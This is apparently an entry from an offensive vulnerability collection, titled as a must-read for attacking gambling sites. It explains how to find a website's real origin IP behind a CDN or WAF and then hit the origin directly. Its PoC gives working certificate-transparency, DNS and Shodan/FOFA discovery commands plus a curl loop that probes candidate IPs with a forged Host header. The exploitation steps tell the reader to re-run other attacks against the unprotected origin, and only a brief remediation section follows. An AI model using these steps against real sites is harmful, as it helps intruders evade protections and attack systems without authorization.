---
title: Origin IP Leak → Bypass WAF and Hit Origin Directly (A Must-Read for Gambling Sites)
cve: None (architectural flaw)
severity: critical
cvss: 9.0
product: Any site behind CDN/WAF
versions: Any
ports: 80, 443, 8080
keywords: origin, cdn, waf, bypass, real ip, origin pull
entry: Origin leaked via subdomains / mail headers / certificate history / SSRF
verified: false
sources: Compiled from public resources (OSINT methods)
---

## Fingerprinting

- Main site response headers contain `server: cloudflare` / `x-cache` / `cf-ray`;
- Multiple business domains hosted on the same IP range.

## Prerequisites

- Target is behind a CDN/WAF, and the origin has no origin-pull ACL.

## PoC

```bash
# 1) Certificate transparency + historical DNS to find the real IP
curl -s "https://crt.sh/?q=%25.target.com&output=json" | jq -r '.[].name_value' | sort -u
dig +short mail.target.com            # Mail servers often connect directly to the origin
dig +short ftp.target.com cpanel.target.com direct.target.com

# 2) Use shodan/fofa syntax to find other IPs with the same body fingerprint
#   http.title:"包网" ("packaged site") or body:"<the same unique JS path>"
```

```bash
# 3) Connect directly to candidate IPs and compare page characteristics (keep the domain in the Host header)
for ip in 1.2.3.4 5.6.7.8; do
  echo "== $ip"; curl -sk -H "Host: target.com" "https://$ip/" -o /dev/null -w '%{http_code} %{size_download}\n'
done
# Verdict: 200 with a size close to the CDN response = origin hit; 403/timeout = origin-pull ACL in place
```

## Exploitation Steps

1. Run step 1 first (passive, no contact with the target);
2. Compare candidate IPs one by one (step 3) to confirm the origin;
3. After connecting directly to the origin, re-run the earlier vulnerability entries — WAF rules usually do not cover the origin;
4. Evidence: the difference between the two responses from the CDN and the origin (size/headers).

## Remediation and Mitigation

- The origin should only allow CDN origin-pull IPs; forbid direct subdomain connections; put mail/panels on separate IPs.
- Periodically self-check real IP exposure from a third-party perspective.

## References

- Public OSINT methods (crt.sh / SecurityTrails / FOFA).
